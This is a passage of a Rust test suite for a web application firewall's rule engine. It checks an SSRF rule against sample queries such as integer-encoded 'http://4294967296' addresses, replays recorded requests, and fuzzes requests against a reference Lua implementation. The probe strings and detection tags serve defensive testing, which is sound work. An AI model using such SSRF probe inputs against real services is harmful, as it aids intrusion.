        assert_eq!(told(&ask(&s, &r)), want, "{kind} ...{}", &body[body.len() - 90..]);
    }
}

/// What 701 asked as CFM shipped it for engine 10 still answers: an edge may be the newer one.
#[test]
fn an_address_of_engine_10() {
    let s = load(&[r#"{"id": 701, "name": "rule_ssrf", "description": "x", "rev": 1, "tag": "SSRF", "tags": ["WAF_SSRF"], "engine_min": 10, "phase": "request",
        "where": [{"t": "scan_all"}], "match": [{"op": "check", "v": "dword_address"}]}"#]);
    for (query, hit) in [("a=tel://2102345678", true), ("a=http://4294967296", false), ("a=http://21307064331", false)] {
        assert_eq!(ask(&s, &form(query, "")).hits.len(), usize::from(hit), "{query}");
    }
}

#[test]
fn recorded() {
    let s = load(&RULES.map(|r| r.2));
    let mut n: BTreeMap<&str, usize> = BTreeMap::new();
    for l in include_str!("fixtures/body.tsv").lines().filter(|l| !l.starts_with('#')) {
        let (hex, want) = l.split_once('\t').unwrap();
        let (v, mut parts, mut at) = (lua::unhex(hex), Vec::new(), 0);
        while at < v.len() {
            let to = at + v[at..].iter().position(|&c| c == b':').unwrap();
            let end = to + 1 + std::str::from_utf8(&v[at..to]).unwrap().parse::<usize>().unwrap();
            parts.push(v[to + 1..end].to_vec());
            at = end;
        }
        let name = |v: &[u8]| *NAMES.iter().find(|n| n.as_bytes() == v).unwrap();
        let r = Req {
            method: ["POST", "GET", "PUT"].into_iter().find(|m| m.as_bytes() == parts[1]).unwrap(),
            uri: parts[2].clone(),
            query: parts[4].clone(),
            body: parts[0].clone(),
            headers: parts[5..].chunks(2).map(|h| (name(&h[0]), h[1].clone())).collect(),
        };
        assert_eq!(less(&drops(&told(&ask(&s, &r)), &r), &r), less(want, &r), "{r:?}");
        want.split(' ').for_each(|w| *n.entry(w).or_default() += 1);
    }
    assert!(n.len() > 110, "{} {n:?}", n.len());
}

#[test]
fn as_the_lua_says() {
    let s = load(&RULES.map(|r| r.2));
    let alone: Vec<RuleSet> = RULES.iter().map(|r| load(&[r.2])).collect();
    let mut g = Gen(std::env::var("BODY_SEED").map_or(0x2545_f491_4f6c_dd1d, |n| n.parse().unwrap()));
    let rounds: usize = std::env::var("BODY_ROUNDS").map_or(5_000, |n| n.parse().unwrap());
    let mut said = Vec::new();
    let mut kinds: BTreeMap<String, usize> = BTreeMap::new();
    let mut none: BTreeMap<u32, usize> = BTreeMap::new();
    // `BODY_RULE=304`: more of one
    let only = std::env::var("BODY_RULE").map_or(0, |n| n.parse().unwrap());
    for (id, ..) in RULES.into_iter().filter(|r| only == 0 || only == r.0) {
        for i in 0..rounds {
            let r = near(&mut g, id);
            let a = ask(&s, &r);
            if i % 16 == 0 {
                for (rule, set) in RULES.iter().zip(&alone) {
                    let of = |a: &Answer| a.hits.iter().find(|h| h.id == rule.0).map(|h| (h.tag.clone(), h.offset, h.number, h.value.clone()));
                    assert_eq!(of(&ask(set, &r)), of(&a), "{} alone: {r:?}", rule.0);
                }
            }
            let t = drops(&told(&a), &r);
            t.split(' ').filter(|w| !w.is_empty()).for_each(|w| *kinds.entry(w.into()).or_default() += 1);
            if !a.hits.iter().any(|h| h.id == id) {
                *none.entry(id).or_default() += 1;
            }
            said.push((r, t));
        }
    }
    let seen = |id: u32| kinds.iter().filter(|(k, _)| k.starts_with(&format!("{id}="))).map(|k| k.1).sum::<usize>();
    let few: Vec<_> = RULES.iter().filter(|r| seen(r.0) * 10 < rounds || none.get(&r.0).is_none_or(|n| n * 8 < rounds)).map(|r| r.0).collect();
    assert!(only != 0 || few.is_empty(), "{few:?}: {none:?} {kinds:?}");
    if std::env::var("BODY_ROUNDS").is_ok() {
        eprintln!("near misses {none:?}\nhits {kinds:#?}");
    }

    let q: Vec<(&str, Vec<u8>)> = said.iter().map(|(r, _)| ("step_c", sent(r))).collect();
    let Some(lua) = lua::ask(&q) else { return };
    let fix = |s: &str| if s == "nil" { String::new() } else { s.to_string() };
    // what 303 finds behind the part that the Lua read (since its rev 2) is its own: `past_what_the_others_read`
    let deep = |t: &str, r: &Req| t.contains("JS_PROTO_DEEP") && r.body.len() > budget(&r.headers);
    let but = |s: String| s.split(' ').filter(|w| !w.starts_with("303=")).collect::<Vec<_>>().join(" ");
    let same = |r: &Req, t: &str, l: &str| match deep(t, r) {
        true => but(less(t, r)) == but(less(l, r)),
        false => less(t, r) == less(l, r),
    };
    let wrong: Vec<_> = said.iter().zip(&lua).filter(|((r, t), l)| !same(r, t, &fix(l))).collect();
    for ((r, t), l) in wrong.iter().take(20) {
        let show = |v: &[u8]| String::from_utf8_lossy(&v[..v.len().min(300)]).into_owned();
        eprintln!("[{t}], the Lua [{l}]: {} {:?} ? {:?} body {:?} {:?}", r.method, show(&r.uri), show(&r.query), show(&r.body), r.headers);
    }
    assert!(wrong.is_empty(), "{} of {}", wrong.len(), said.len());
    if std::env::var("CFM_WAF_LUA_RECORD").is_ok() {
        let mut f = String::from(
            "# A request in hex (its body, method, path, path as sent, query, and each header's name and\n\
             # value, each behind its length and a `:`), what CFM's Lua says of it, `/1` where 307's\n\
             # fetches from elsewhere. Written by tests/body.rs (CFM_WAF_LUA_RECORD=1).\n",
        );
        // CFM's tests hold the rules it ships to these
        RULES.iter().for_each(|r| f.push_str(&format!("# rule: {}\n", r.2.trim_end().replace('\n', " "))));
        let mut n: BTreeMap<String, usize> = BTreeMap::new();
        // an answer that is a rule's only one more often
        let most = |w: &str| match w {
            "" => 300,
            _ if RULES.iter().any(|r| w.split_once('=').is_some_and(|w| w.1 == r.1)) => 40,
            _ => 8,
        };
        for ((r, _), l) in said.iter().zip(&lua) {
            let new = l.split(' ').any(|w| *n.get(w).unwrap_or(&0) < most(w));
            let v = sent(r);
            if new && v.len() < 400 {
                l.split(' ').for_each(|w| *n.entry(w.into()).or_default() += 1);
                f.push_str(&format!("{}\t{l}\n", lua::hex(&v)));
            }
        }
        std::fs::write(concat!(env!("CARGO_MANIFEST_DIR"), "/tests/fixtures/body.tsv"), f).unwrap();
    }
}
